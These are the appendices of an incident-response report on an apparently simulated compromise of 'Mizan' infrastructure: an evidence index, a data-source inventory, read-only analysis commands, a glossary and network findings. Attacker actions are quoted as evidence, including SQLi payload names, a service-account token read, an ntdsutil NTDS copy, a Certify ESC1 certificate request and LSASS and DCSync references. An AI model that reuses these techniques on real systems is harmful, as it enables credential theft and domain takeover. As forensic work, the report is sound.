| EVID-010 | AppGW attacker requests (`/admin/Default.aspx` 84,668; sole external client `37.27.52.19`) | ELK Logs | `logs-azure.application_gateway-mizan.window.jsonl`; `derived/appgw_attacker_uris.txt` | — |
| EVID-011 | SQLi payloads (`/Track.aspx?ref=`, `COPY FROM PROGRAM`, `DELETE FROM artex_out`) | ELK Logs | `logs-azure.application_gateway-mizan.window.jsonl`; `logs-mizanpay.api-mizan.window.jsonl` | — |
| EVID-012 | KYC upload accept/reject decisions (extension-filter bypass) | ELK Logs | `logs-mizanpay.upload-mizan.window.jsonl` | — |
| EVID-013 | Web-shell command interface (`f/put/sh.ASHX`) | ELK Logs | `logs-iis.access-mizan.window.jsonl`; `evidence/iis_webshell.jsonl` | — |
| EVID-014 | App-pool execution of web-shell commands (parent `w3wp.exe`) | ELK Logs | `evidence/sysmon_attacker_procs.jsonl` | — |
| EVID-015 | Uploaded tool/shell SHA-256 catalogue | Azure Logs | `law-mizan-soc/MizanUpload_CL.jsonl`; `evidence/azure_uploads.txt` | L143–179 |
| EVID-016 | WAF rule events + SQLi `UPDATE admin_users` | Azure Logs | `law-mizan-soc/AGWFirewallLogs.jsonl` | L1136/1145/1147 |
| EVID-020 | web01 Sysmon web-shell commands (whoami, LSASS dump, `net use svc_settle`) | ELK Logs | `evidence/sysmon_attacker_procs.jsonl` | — |
| EVID-021 | web01 RunCommand scripts (pass-the-hash `adm.r.cruz`, `pth.bat`) | ELK Logs | `evidence/ps_attacker_scripts.jsonl` | — |
| EVID-022 | Explicit-credential logons (4648) `svc_settle`/`adm.r.cruz`/`svc_deploy` | ELK Logs | `evidence/security_4648_explicit.jsonl` | — |
| EVID-023 | IMDS managed-identity token theft (`script26`) | ELK Logs | `evidence/ps_attacker_scripts.jsonl` | — |
| EVID-024 | MDE web-shell / web-server post-exploitation detection | ELK Logs | `evidence/mde_highlights.txt` | — |
| EVID-030 | lnx01 attacker commands as `postgres` (auditd) | ELK Logs | `logs-auditd.log-mizan.window.jsonl`; `evidence/auditd_attacker_cmds.txt` | — |
| EVID-031 | Kubelet `10250 /run` exec abuse + port-scan | ELK Logs | `evidence/lnx01_k8s_pivot.txt`; `logs-auditd.log` | — |
| EVID-032 | Deployment kubeconfig read | ELK Logs | `logs-auditd.log` | L2250626 |
| EVID-033 | `payments/deployer` SA secret reads (k8s audit) | ELK Logs | `logs-k8s.audit-mizan.window.jsonl` | — |
| EVID-034 | SA-token theft (`cat …/serviceaccount/token`) | ELK Logs | `logs-auditd.log` | — |
| EVID-035 | LDAP recon `/tmp/ld.py` (`dc01:636`) | ELK Logs | `evidence/lnx01_scripts.txt`; `logs-auditd.log` | — |
| EVID-036 | `settlement-ad` secret → `svc_settle` credential | ELK Logs | `logs-k8s.audit`; `evidence/lnx01_secrets_and_loot.txt` | — |
| EVID-040 | DCSync (4662 replication; refused/partial vs full) | ELK Logs | `evidence/security_4662_replication.jsonl` | L2559254/L2557876/L2558890/L2361770–2361792 |
| EVID-041 | AD CS ESC1 issuances (4886/4887) | ELK Logs | `evidence/security_adcs_4886_4887_4888.jsonl` | — |
| EVID-042 | PKINIT TGT (4768 PreAuthType 16) | ELK Logs | `evidence/security_kerberos_pkinit.jsonl` | — |
| EVID-043 | dc01 Sysmon (reg save, ntdsutil, Certify, Rubeus, mk) | ELK Logs | `evidence/sysmon_attacker_procs.jsonl` | — |
| EVID-044 | ca01 4688 verbatim Kerberos-abuse chain | Forensics Triage | `evidence/ca01_host_process_events.txt` | — |
| EVID-045 | ca01 cert events + 4898 template flags | Forensics Triage | `evidence/ca01_cert_events.txt` | — |
| EVID-046 | Prefetch/Amcache on-disk tool execution | Forensics Triage | `evidence/prefetch_tools.txt`; `evidence/windows_amcache.txt` | — |
| EVID-050 | RunCommand Activity Log records | ELK/Azure | `logs-azure.activitylogs-mizan.window.jsonl`; `AzureActivity.jsonl` | L425 |
| EVID-051 | Recovered RunCommand script bodies / playbook | ELK Logs | `evidence/runcommand_scripts.jsonl`; `evidence/runcommand_playbook.txt` | — |
| EVID-052 | `findstr "MizanPay-Deploy"` SP-secret discovery | ELK Logs | `logs-system.security`; `evidence/sysmon_attacker_procs.jsonl` | L1146516/L1146518 |
| EVID-053 | dc01 hive/LSASS/NTDS dump (`script19`) | ELK Logs | `evidence/ps_attacker_scripts.jsonl` | — |
| EVID-054 | ws02 mimikatz / `Add-MpPreference` / `esentutl` | ELK Logs | `evidence/ps_attacker_scripts.jsonl` | — |
| EVID-055 | Decoded RunCommand payloads (staging/collections) | ELK Logs | `evidence/runcommand_decoded_payloads.txt` | — |
| EVID-060 | ws01 payload staging (`script74` curl) | ELK Logs | `evidence/ps_attacker_scripts.jsonl` | — |
| EVID-061 | ws01 `\IT\*` scheduled tasks (4698) — benign | ELK Logs | `evidence/security_4697_4698_services.jsonl` | — |
| EVID-062 | ws04 lateral movement to dc01 `artx` | ELK Logs | `evidence/security_4648_explicit.jsonl`; `evidence/sysmon_attacker_procs.jsonl` | — |
| EVID-063 | MDE browser/DPAPI theft detection | ELK Logs | `evidence/mde_highlights.txt` | — |
| EVID-070 | Entra app creation `pentest-i200-test` | Azure Logs | `entra-mizan/directoryAudits.jsonl`; `evidence/entra_audit_attacker.txt` | L511–513 |
| EVID-071 | GA grants outside PIM | Azure Logs | `entra-mizan/directoryAudits.jsonl` | L392/418/765 |
| EVID-072 | `SIM-Vendor` backdoor credential | Azure Logs | `entra-mizan/directoryAudits.jsonl`; `evidence/entra_audit_attacker.txt` | L388–390/397 |
| EVID-073 | Entra sign-in corroboration (helpdesk.temp success, spray) | Azure Logs | `entra-mizan/signIns-*.jsonl`; `evidence/azure_entra_signins.txt` | — |
| EVID-080 | NTDS.dit exfil via `f.ASHX` (100,663,523 B) | ELK Logs | `logs-iis.access-mizan.window.jsonl`; `evidence/iis_webshell.jsonl` | — |
| EVID-081 | Egress proxy to C2 | ELK Logs | `logs-mizan_egress.proxy-mizan.window.jsonl` | — |
| EVID-082 | Exfil byte reconciliation | ELK Logs | `evidence/appgw_bytes.txt`; `evidence/iis_attacker_bytes.txt`; `evidence/exfil_bytes_reconciliation.txt` | — |
| EVID-083 | k8s secret base64 collection | ELK Logs | `logs-auditd.log`; `evidence/auditd_attacker_cmds.txt` | L217474/L217546/L217582 |
| EVID-084 | Corporate-data staging (`script95/98/99`) | ELK Logs | `evidence/runcommand_decoded_payloads.txt` | — |
| EVID-085 | MDE "Remote exfiltration activity" | ELK Logs | `evidence/mde_highlights.txt` | — |
| EVID-086 | Storage backup blobs via SAS | Azure Logs | `law-mizan-soc/StorageBlobLogs.jsonl`; `evidence/azure_storage_backups.txt` | L159257–159262 |
| EVID-090 | Lab alerts (965) | ELK Logs | `ELASTIC-LIVE-20261207/events/security-alerts.ndjson` | — |
| EVID-091 | Alert rule names/counts | ELK Logs | `security-alerts.ndjson`; `evidence/security_pass_summary.txt` | — |
| EVID-092 | Detection summary | ELK Logs | `evidence/mde_detections.summary.txt` | — |
| EVID-100 | Dataset inventory / coverage / `helpdesk.temp` origin | ELK/Azure | `derived/discovery.json`; `evidence/helpdesk_temp_origin.txt`; `logs-mizan_dc.powershell_classic`; `logs-azure.provisioning` | L25899/L53538/L54614; `_id AaJMadS-1sivRz9QtOEs` |
| EVID-101 | Discovery per-stream inventory | ELK Logs | `derived/discovery.json` | — |
| EVID-102 | DNS-audit coverage gap | ELK Logs | `derived/discovery.json` (`logs-mizan_dc.dns_audit` ends 18:49Z) | — |
| EVID-103 | `mizanpay.app` / `azure.provisioning` window gap | ELK/Azure | `derived/discovery.json` | — |
| EVID-104 | dc01 `.evtx` collection gap | Forensics Triage | `evidence/windows_evtx_scan.txt` | — |
| EVID-105 | Triage collection inventory (20) | Forensics Triage | `evidence/triage_inventory.txt` | — |
| EVID-106 | MDE detection-status analysis | ELK Logs | `evidence/mde_status_analysis.txt` | — |
| EVID-110 | RunCommand action catalogue | ELK Logs | `evidence/runcommand_catalog.txt` | — |
| EVID-130 | MDE named detections/tooling | ELK Logs | `evidence/mde_highlights.txt` | — |
| EVID-131 | MDE `Detected`-only / `action=null` | ELK Logs | `evidence/mde_status_analysis.txt` | — |
| EVID-132 | MDE unique detections (239) | ELK Logs | `evidence/mde_detections.jsonl` | — |
| EVID-133 | MDE detection summary | ELK Logs | `evidence/mde_detections.summary.txt` | — |
| EVID-140 | Browser/DPAPI theft script bodies | ELK Logs | `evidence/runcommand_decoded_payloads.txt` | — |
| EVID-141 | MDE browser-theft detection | ELK Logs | `evidence/mde_highlights.txt` | — |
| EVID-142 | MDE `esentutl` credential dump | ELK Logs | `evidence/mde_highlights.txt`; `evidence/ps_attacker_scripts.jsonl` | — |
| EVID-150 | Prefetch tool last-run times | Forensics Triage | `evidence/prefetch_tools.txt` | — |
| EVID-151 | Amcache execution records | Forensics Triage | `evidence/windows_amcache.txt` | — |
| EVID-152 | Defender MPLog (tool hashes/classification) | Forensics Triage | `evidence/dc01_defender_mplog.txt` | — |
| EVID-160 | MFT/USN file-creation timeline | Forensics Triage | `evidence/windows_file_timeline.txt` | — |
| EVID-161 | Per-host staging families | Forensics Triage | `evidence/windows_attacker_paths.txt` | — |
| EVID-162 | Registry persistence scan | Forensics Triage | `evidence/windows_registry_persistence.txt` | — |
| EVID-170 | dc01 MPLog detection (HackTool/Mimikatz, ASR AUDIT) | Forensics Triage | `evidence/dc01_defender_mplog.txt` | — |
| EVID-171 | Defender registry artefacts | Forensics Triage | `evidence/windows_registry_defender.txt` | — |
| EVID-180 | Raw-token `.evtx` scan | Forensics Triage | `evidence/windows_evtx_scan.txt` | — |
| EVID-181 | ca01 cert events (ESC1 definitive) | Forensics Triage | `evidence/ca01_cert_events.txt` | — |
| EVID-182 | Strict `.evtx` record extraction | Forensics Triage | `evidence/windows_evtx_attacker.txt` | — |
| EVID-190 | No attacker persistence (KAPE results) | Forensics Triage | `evidence/windows_kape_results.txt` | — |
| EVID-192 | No attacker Run keys/tasks/listeners | Forensics Triage | `evidence/windows_registry_persistence.txt` | — |
| EVID-200 | ca01 verbatim `krbtgt` DCSync (4688) | Forensics Triage | `evidence/ca01_host_process_events.txt` | — |
| EVID-201 | ca01 ESC1 template/issuance | Forensics Triage | `evidence/ca01_cert_events.txt` | — |
| EVID-210 | fs01 Sysmon attacker command lines | Forensics Triage | `evidence/fs01_sysmon_attacker_commands.txt` | — |
| EVID-211 | fs01 `cloudadmin` ROPC attempt | Forensics Triage | `evidence/fs01_sysmon_attacker_commands.txt` | — |
| EVID-212 | fs01 k8s API pivot (client cert) | Forensics Triage | `evidence/fs01_sysmon_attacker_commands.txt` | — |
| EVID-213 | fs01 share sweep (`svc_settle`) | Forensics Triage | `evidence/fs01_sysmon_attacker_commands.txt` | — |
| EVID-213a | Entra sign-in contradiction (`50126`) | Azure Logs | `entra-mizan/signIns-interactiveUser.jsonl`; `evidence/azure_entra_signins.txt` | — |
| EVID-220 | Registry manifest-poison history | Forensics Triage | `evidence/lnx01_attacker_workspace.txt` | — |
| EVID-221 | Rogue `hj/app/settle.py` (key/env/token stealer) | Forensics Triage | `evidence/lnx01_c2_download_and_stragglers.txt` | — |
| EVID-222 | k8s02 `HIJACK-MARKER-v2` hourly re-execution | Forensics Triage | `evidence/k8s_egress_triage.txt` | — |
| EVID-223 | Probe pod `pentest-hijack-check` | ELK Logs | `logs-k8s.audit`; `evidence/lnx01_attacker_workspace.txt` | — |
| EVID-230 | WAF/upload edge corroboration | Azure Logs | `law-mizan-soc/AGWFirewallLogs.jsonl`; `MizanUpload_CL.jsonl`; `evidence/azure_uploads.txt` | — |
| EVID-240 | AzureActivity RunCommand reconciliation | Azure Logs | `law-mizan-soc/AzureActivity.jsonl`; `evidence/azure_runcommand.txt` | — |
| EVID-241 | ARM snapshot (RunCommand extensions empty) | Azure Logs | `azure-state/vm-run-commands.json` | — |
| EVID-250 | Entra audit attacker operations | Azure Logs | `evidence/azure_entra_audits.txt`; `entra-mizan/directoryAudits.jsonl` | — |
| EVID-251 | Graph-API recon from C2 | Azure Logs | `evidence/azure_entra_recon.txt`; `defender-xdr/hunting/GraphAPIAuditEvents.jsonl` | — |
| EVID-252 | Final role assignments (3 GA holders) | Azure Logs | `entra-mizan-state/roleAssignments.jsonl` | — |
| EVID-253 | Entra sign-ins (spray/lockout, helpdesk.temp success) | Azure Logs | `defender-xdr/hunting/EntraIdSignInEvents.jsonl`; `evidence/azure_entra_signins.txt` | L10411 |
| EVID-260 | Key Vault secret reads | Azure Logs | `law-mizan-soc/AzureDiagnostics.jsonl`; `evidence/azure_keyvault.txt` | L97803/97834/127303–127305 |
| EVID-261 | Six backup blobs pulled via SAS | Azure Logs | `law-mizan-soc/StorageBlobLogs.jsonl`; `evidence/azure_storage_backups.txt` | L159257–159262 |
| EVID-262 | M365/Office telemetry (no mailbox exfil) | Azure Logs | `law-mizan-soc/OfficeActivity.jsonl`; `m365-ual/ual.jsonl`; `evidence/azure_m365.txt` | — |
| EVID-263 | Azure Diagnostics (AuditEvent) | Azure Logs | `law-mizan-soc/AzureDiagnostics.jsonl` | — |
| EVID-264 | Storage blob access logs | Azure Logs | `law-mizan-soc/StorageBlobLogs.jsonl` | L159257–159262 |
| EVID-270 | Defender XDR corroboration | Azure Logs | `defender-xdr/hunting/*.jsonl`; `evidence/azure_defender_xdr.txt` | — |
| EVID-271 | Defender XDR upload/tool file events | Azure Logs | `defender-xdr/hunting/DeviceFileEvents.jsonl`; `evidence/azure_uploads_tools_dfe.txt` | — |
| EVID-300 | Network capture corpus — NF findings (SQLi, upload, PostgreSQL RCE, kubelet, LDAP, tooling) | Network Logs & PCAPs | 19 run captures `20261206T1848Z`; web01 `http.log`; lnx01 flows | — |
| EVID-301 | Network capture coverage & rollover gaps | Network Logs & PCAPs | `capinfos.tsv`; 3 baseline captures `20261206T0410Z` | — |
| EVID-340 | Memory-image corpus inventory (11 Windows + 4 Linux archives) | Memory Dumps | `network_forensics`/`memory_forensics/evidence_inventory.md` | — |
| EVID-341 | Memory coverage limits (strings-only web01/ca01; no hashdump/lsadump) | Memory Dumps | `memory_forensics/limitations.md` | — |
| EVID-343 | Direct C2 tooling fetch failed (`code=000`); Caddy banner | Memory Dumps | `linux_proc_context.txt` (MF-11) | — |
| EVID-346 | Attacker backdoor listener `up.py:9911` running at collection | Memory Dumps | `linux_proc_context.txt` (MF-10) | — |
| EVID-352 | ws02 fleet credential harvesting (mimikatz + comsvcs MiniDump) | Memory Dumps | `ws0{2..7}_mem_strings_*.txt` (MF-19) | — |
| EVID-380 | Full-disk image corpus inventory (8 hosts staged) | Forensics Image | `disk_forensics/evidence_inventory.md` | — |
| EVID-381 | Disk coverage limits (no `$MFT`; ws01–ws07 not staged) | Forensics Image | `disk_forensics/limitations.md` | — |
| EVID-382 | Web shells resident in `uploads/kyc/` | Forensics Image | `web01_webshells_redacted.txt` (DF-20) | — |
| EVID-383 | Egress proxy allow-list (C2 allow) + haproxy verdicts (recon 403) | Forensics Image | `/etc/mizan-egress/allow-ip.txt`; `haproxy.log` (DF-37/DF-38) | — |
| EVID-384 | CA-side ESC1 issuance + ca01 Rubeus pass-the-ticket | Forensics Image | `ca01_host_summary.txt`; `MizanChain-Root-CA.edb` (DF-42/DF-44) | — |
| EVID-385 | ca01 Treasury-share discovery (`net view`) | Forensics Image | `ca01_runcommand_playbook_redacted.txt` (DF-43) | — |
| EVID-386 | dc01 `artx` share (Everyone, READ) + loot package | Forensics Image | `dc01_host_summary.txt` (DF-46) | — |
| EVID-388 | dc01 **local** SYSTEM DCSync success (`C:\Temp\rep.txt`) | Forensics Image | `dc01_host_summary.txt` (DF-48) | — |
| EVID-391 | fs01 second independent RunCommand pivot | Forensics Image | `fs01_runcommand_playbook_redacted.txt` (DF-51) | — |
| EVID-392 | fs01 Treasury/Finance/HR/IT `loot.zip` (2,462,555 B) uploaded | Forensics Image | `fs01_host_summary.txt`; `C:\Temp\i267\loot.zip` (DF-52) | — |
| EVID-393 | fs01 hybrid-identity abuse (Provisioning Agent restart + new app credential) | Forensics Image | `fs01_hybrid_identity_notes_redacted.txt` (DF-53) | — |
| EVID-395 | fs01 k8s admin kubeconfig theft + failed API pivot (`code=000`) | Forensics Image | `fs01_host_summary.txt` (DF-55) | — |
| EVID-396 | fs01 interactive RDP side-session as `adm.r.cruz` | Forensics Image | `TS-*.evtx`; `Security.evtx` 4624 type-10 (DF-56) | — |
| EVID-420 | Cross-source correlation matrix (C-01…C-35) | Correlation | `correlation/correlation.md` | — |
| EVID-421 | Cross-source disagreements register (D-01…D-10) | Correlation | `correlation/disagreements.md` | — |

> **Note on the index.** References are report-local identifiers; they do not collide with the original
> `_id` values or finding IDs. The original per-finding provenance (stream → evidence file → line → `_id`
> → timestamp) remains authoritative in `investigation/findings.md` and `investigation/timeline.md`.
> A few rows are retained as **supporting/index-only entries** and are not cited individually in the body
> (`EVID-063`, `EVID-092`, `EVID-106`, `EVID-162` — whose findings cite the primary MDE/triage references);
> `EVID-420`/`EVID-421` are cited in §4.10.

### Appendix B — Objective and Question Validation

**B.1 The ten objectives** (reproduced in §2.2) — full assessment
in §11.

| # | Objective | Status |
|---|---|---|
| 1 | Establishing the evidence and timeline | Supported |
| 2 | Initial access: WAF → IIS → API → database | Supported |
| 3 | Kubernetes compromise and first domain credential | Supported |
| 4 | AD compromise, refused DCSync, and certificate escalation | Supported |
| 5 | Azure Run Command and domain hash acquisition | Supported |
| 6 | ws01 credential theft and lateral movement | Supported (sub-claim `cloudadmin` ROPC **contradicted**) |
| 7 | Entra ID Global Administrator escalation | Supported |
| 8 | Sensitive data access and exfiltration | Supported |
| 9 | Detection coverage and incident timeline | Supported |
| 10 | Final IR briefing and evidence gaps | Supported |

**B.2 The six analysis questions** (`investigation/Qs.md`; comprehensive answers in
`investigation/Qs_answers.md`) and where this report addresses them.

| # | Question | Answered in this report |
|---|---|---|
| 1 | Where does each major event first show up, and in which source? | §6 (master timeline, with source column); §4 per-finding Timeline |
| 2 | Which accounts/credentials did ARTEX use, and the first event each appears? | §7.3/§7.8; §4.3–4.6 (first-use timestamps: `svc_settle` 19:18, `MizanPay-Deploy` 19:40, `adm.r.cruz` 20:33/20:35, `helpdesk.temp` 19:24/20:59, `krbtgt` 20:55, `svc_deploy` 23:54) |
| 3 | How did it move between hosts, on-prem, cloud and cluster? | §5 (kill chain); §4.2 (kubelet/k8s), §4.4 (RunCommand), §4.5 (lateral), §4.6 (Entra) |
| 4 | What did it leave behind to keep access? | §4.9 (F19 no host persistence; F22 poisoned image); §4.6 (Entra backdoor apps + GA) |
| 5 | What did it do in the quiet stretches between major events? | §6 (pre-window RunCommand recon 18:00–18:12; browser/DPAPI harvest 21:02–21:18; staging 23:47–23:59) |
| 6 | Which detections would have fired, and when? | §10; §4.9 (F9, F13); §6 detection rows |

### Appendix C — Data-Source Inventory

Full per-stream counts (documents, bytes, SHA-256, timestamp head/tail, sampled field types) are in the
preserved `investigation/data_sources.md` and `derived/discovery.json`.

**C.1 `ELK Logs/ELASTIC-LIVE-20261207/events/` — 47 data streams, 24,139,154 documents, ~70.4 GB.**
Coverage 2026-11-30 → 2026-12-07T15:48Z. Representative streams used in this report:

| Category | Streams (representative) |
|---|---|
| Windows security / AD / Kerberos / AD CS | `logs-system.security`, `logs-windows.sysmon_operational`, `logs-windows.powershell_operational`, `logs-mizan_dc.powershell_classic`, `logs-mizan_dc.dns_audit`, `logs-mizan_windows.winrm` |
| Endpoint detection | `logs-microsoft_defender_endpoint.log` (322,818 docs) |
| Linux / Kubernetes | `logs-auditd.log`, `logs-k8s.audit` |
| Web / application edge | `logs-azure.application_gateway`, `logs-iis.access`, `logs-mizanpay.upload`, `logs-mizanpay.api`, `logs-mizanpay.app` |
| Network egress | `logs-mizan_egress.proxy` |
| Azure/Entra forwarded | `logs-azure.activitylogs`, `logs-azure.auditlogs`, `logs-azure.signinlogs`, `logs-azure.graphactivitylogs`, `logs-azure.provisioning` |
| Detection output | `security-alerts.ndjson` (965 alerts / 16 rules) |

**C.2 `Forensics Triage/extracted/` — 20 collections (~7.4 GB).**
11 Windows KAPE collections (Prefetch, Amcache, `$MFT`/`$UsnJrnl`, Registry hives, `.evtx`), 5 Windows
metadata sets, and 4 Linux/k8s/egress collections. Inventory in `evidence/triage_inventory.txt`.
Collection gaps: dc01 `.evtx` (0), ws04 Prefetch, ca01/ws05 Amcache.

**C.3 `Azure Logs/` — ~25 GB.**

| Source | Content | Coverage |
|---|---|---|
| `law-mizan-soc/` (Sentinel) | 35 tables (`AGWFirewallLogs`, `AzureDiagnostics`, `AzureActivity`, `StorageBlobLogs`, `MizanUpload_CL`, `OfficeActivity`, …) | 12-06 02:00 → 12-07 08:00 |
| `law-agenticir-mizan-tenant/` | 10 tables (earlier workspace) | filtered |
| `defender-xdr/hunting/` | 28 tables (`DeviceNetworkEvents`, `DeviceLogonEvents`, `IdentityQueryEvents`, `DeviceFileEvents`, `DeviceRegistryEvents`, `CloudAppEvents`, `GraphAPIAuditEvents`, `EntraIdSignInEvents`, …) | from 12-05 |
| `entra-mizan/` + `entra-mizan-state/` | directory audits, sign-ins, users/apps/SPs/roleAssignments/CA policies | 12-06 → 12-07 |
| `m365-ual/`, `m365-exchange/` | Purview UAL, mailboxes, message-trace | from 12-06 |
| `activity-log/`, `azure-state/` | Azure Activity Log, ARM state snapshot | 12-03 → 12-07 |
| Archived diagnostic blobs | Key Vault / Storage / NSG diagnostics | 12-06 → 12-07 |

**C.4 `Network Logs & PCAPs/` — 22/22 captures (~26 GB).** 19 run captures (`20261206T1848Z`) + 3 baseline
captures (`20261206T0410Z`), SHA-256-verified; shipped **Zeek** (406 files) + **Suricata** (76 files).
Coverage and gaps in §3.4 and `network_forensics/evidence_inventory.md`.

**C.5 `Memory Dumps/` — 11 Windows images + 4 Linux process archives.** Volatility 3.2.28.2; collection
2026-12-07T12:25–13:05Z; strings-only for web01/ca01. Inventory in `memory_forensics/evidence_inventory.md`.

**C.6 `Forensics Image/` — 8 hosts staged.** lnx01, web01, k8s01, k8s02, egress01, ca01, dc01, fs01;
read-only `libguestfs` pipeline. ws01–ws07 downloaded but not staged. Inventory in
`disk_forensics/evidence_inventory.md`.

**C.7 Cross-source correlation.** `correlation/correlation.md` (C-01…C-35) and
`correlation/disagreements.md` (D-01…D-10).

### Appendix D — Reproducible Queries and Commands

All commands are **read-only**. The complete, copy-pasteable set is preserved in
`investigation/queries.md` (§0–§16) and the scripts in `investigation/scripts/`. Summary by section:

| § | Purpose | Command / method |
|---|---|---|
| 0 | Discovery / inventory | `python3 scripts/discover.py`; `python3 scripts/hostmap.py` |
| 1 | Window extraction | `bash scripts/extract_window.sh` → `derived/window/*.window.jsonl` |
| 2 | AD/Kerberos/AD CS/DCSync pass | `python3 scripts/security_pass.py` → `evidence/security_*.jsonl` |
| 3 | Alert inventory (965/16) | Python count over `security-alerts.ndjson` on `kibana.alert.rule.name` (flat dotted keys) |
| 4 | Initial access (AppGW→IIS→API→DB) | `grep` over `derived/appgw_attacker_uris.txt`; `FROM PROGRAM`; upload decisions; IIS `.ASHX` bytes |
| 5 | Kubernetes + first domain cred | k8s audit parse for `payments:deployer`/`k.haddad`; `grep` `ld.py`/`kubeconfig` in `auditd_attacker_cmds.txt` |
| 6 | AD/DCSync/ESC1/RunCommand | parse `security_4662_replication.jsonl` (exclude gMSA); `MizanVPNUser`; PKINIT `PreAuthType` |
| 7 | SP-secret discovery + RunCommand | `grep "MizanPay-Deploy"`; `grep -c RUNCOMMAND/ACTION`; `appId 91327cda…` |
| 8 | Entra GA escalation | `cat evidence/entra_audit_attacker.txt`; `Add member to role outside of PIM`; attacker-IP sign-ins |
| 9 | Egress / exfil | egress-proxy parse (`verdict`, `destination.domain`) |
| 10 | Sysmon process tree | parse `evidence/sysmon_attacker_procs.jsonl` command lines |
| 11 | RunCommand bodies (F12) | `python3 scripts/runcommand_extract.py` → 690 rows / 100 scripts; catalog/decoded playbook |
| 12 | MDE detections (F13) | unique detection keys; `detectionStatus`/`action` counters (show `action=null`) |
| 13 | Exfil byte reconciliation (F8) | AppGW `sentBytes`/`receivedBytes`; IIS response/request body bytes where XFF = attacker |
| 14 | `helpdesk.temp` origin (F11#1) | `grep` cleartext password/`Description` in `logs-mizan_dc.powershell_classic` |
| 15 | Host-triage (Phase 9) | Prefetch decode (`/tmp/opencode/pfdecode.py`); Amcache (regipy); ca01 `.evtx` (`python-evtx`); MPLog UTF-16LE; `.evtx` raw-token scan |
| 16 | Azure Logs (Phase 10) | WAF (`AGWFirewallLogs`); uploads (`MizanUpload_CL`); RunCommand (`AzureActivity`/`activity-log`); Entra (`directoryAudits`/`signIns`/`GraphAPIAuditEvents`); Key Vault (`AzureDiagnostics` `AuditEvent`); Storage (`StorageBlobLogs` `GetBlob`/SAS); M365 (`mailboxes.json`/UAL) |

**Environment notes.** Source NDJSON files are large (up to 20 GB) — use timestamp-prefix `rg` or
streaming Python. Derived window slices (`derived/window/`) carry provenance. MDE `@timestamp` is ingest
time; use `event.created`/`process.start`. Azure parsed fields live inside `event.original` (raw JSON) for
some sources; Key Vault audit lives in `AzureDiagnostics` (`Category=AuditEvent`).

### Appendix E — Glossary

| Term | Meaning |
|---|---|
| **AD CS** | Active Directory Certificate Services — the Windows PKI role abused via ESC1. |
| **AppGW / WAF** | Azure Application Gateway and its Web Application Firewall; ran in **Detection** (not Prevention) mode. |
| **ATT&CK** | MITRE Adversarial Tactics, Techniques & Common Knowledge framework. |
| **C2** | Command-and-control infrastructure (`artex.agenticir.si` = `37.27.52.19`). |
| **DCSync** | Abuse of AD directory-replication rights (`DS-Replication-Get-Changes[-All]`) to extract password hashes; event 4662. |
| **DPAPI** | Windows Data Protection API — protects user secrets; master keys were harvested fleet-wide. |
| **ESC1** | AD CS misconfiguration allowing a low-privileged enrollee to request a certificate for an arbitrary subject/SAN. |
| **ESR / ASR** | Attack Surface Reduction rules (Microsoft Defender) — observed in **Audit**, not Block. |
| **Golden Ticket** | Forged Kerberos TGT using the `krbtgt` hash (obtained here via DCSync). |
| **IFM** | AD "Install From Media" — `ntdsutil … ifm create full` produces a copy of NTDS.dit. |
| **Kubelet / `/run`** | The Kubernetes node agent; its unauthenticated `/run` endpoint allows command execution inside pods (port 10250). |
| **LSASS** | Windows Local Security Authority Subsystem — memory dumped for credentials. |
| **MDE** | Microsoft Defender for Endpoint — endpoint detection platform; detected but did not block. |
| **NDJSON** | Newline-delimited JSON (one Elasticsearch hit per line in the ELK export). |
| **NTDS.dit** | The Active Directory database file — exfiltrated (100,663,296 B transferred) here. |
| **PIM** | Privileged Identity Management — just-in-time role activation; the GA grants here were made **outside PIM** (permanent). |
| **PKINIT** | Kerberos public-key (certificate) initial authentication — used with the ESC1 cert to obtain a TGT. |
| **ROPC** | OAuth2 Resource-Owner-Password-Credentials grant — the failed `cloudadmin` token attempt. |
| **Run Command** | Azure VM extension that executes a script as SYSTEM on a VM (`RUNCOMMAND/ACTION`) — the fleet-wide execution vector. |
| **SAS** | Azure Storage Shared Access Signature — used to pull the six backup blobs. |
| **Service principal (SP)** | Azure AD application identity — `MizanPay-Deploy` was abused for RunCommand. |
| **Triage / KAPE** | Per-host forensic collection (Prefetch, Amcache, `$MFT`/`$UsnJrnl`, Registry, `.evtx`). |
| **TGT / TGS** | Kerberos Ticket-Granting Ticket / service ticket. |
| **PCAP** | Packet capture (full network frames); 22 captures covering all 15 hosts were analysed. |
| **Zeek / Suricata** | Network-analysis framework (Zeek) and IDS (Suricata); their shipped output was used, not re-run. |
| **Volatility (DTB/KDBG/ISF)** | Memory-forensics framework and its address-translation artefacts; version 3.2.28.2 used here. |
| **VHD / libguestfs / guestfish** | Virtual-disk image format and the read-only Linux tooling used to read the disk images. |
| **Tailscale** | Mesh VPN; the attacker C2 host also presented a Tailscale FQDN (`artex.tail8bbedf.ts.net`). |
| **RDP / TS (RCM/LSM)** | Remote Desktop / Terminal Services; the session-manager events used to date the fs01 side-session. |
| **gMSA / AAD Connect Provisioning Agent** | Group-managed service account and the Microsoft hybrid-identity agent controlled on fs01 (`pGMSA_59e1fd0b$`). |
| **0x000020f7 / RPC 1825** | `GetNCChanges` failure code indicating a refused replication request (remote DCSync). |
| **Capture spool** | Per-host directory holding a machine's own packet capture (provenance of the shipped PCAPs). |

### Appendix F — Additional-phase finding register (NF / MF / DF / C / D)

Full per-finding detail (evidence files, lines, provenance) is preserved under `network_forensics/`,
`memory_forensics/`, `disk_forensics/` and `correlation/`. Times are UTC.

**F.1 Network findings — `Network Logs & PCAPs/` (NF-01…NF-16)**

| ID | Finding | Host / time | Conf. |
|---|---|---|---|
| NF-01 | Internet-facing SQLi `/Track.aspx?ref=` (+`/api/track`) from `37.27.52.19` | web01 · 18:54–23:41Z | High |
| NF-02 | Unrestricted KYC upload dropped ASPX/ASHX web shells into `uploads/kyc/` | web01 · from 18:56:33Z | High |
| NF-03 | SQLi → PostgreSQL `COPY … FROM PROGRAM` OS RCE as `postgres` | lnx01 · 19:13–23:38Z | High |
| NF-04 | lnx01 port-swept the k8s subnet (10250/8443/8080/… + 30000–30600) | lnx01→10.10.3.0/24 · from 19:13Z | High |
| NF-05 | Credentialed LDAP/AD enum as `MIZAN\svc_settle` via `/tmp/ld.py` → dc01:636 | lnx01→dc01 · 19:24Z | High |
| NF-06 | Second-stage tooling pulled (`/lib.tgz`; `mk.exe` 1,355,264 B, `Certify.exe` 995,840 B) | lnx01, web01 · 20:28–20:30Z | High |
| NF-07 | AD CS ESC1 `Certify … --template MizanVPNUser --upn adm.r.cruz@…` | web01/ca01/dc01 · 20:31:30–20:32:36Z | High |
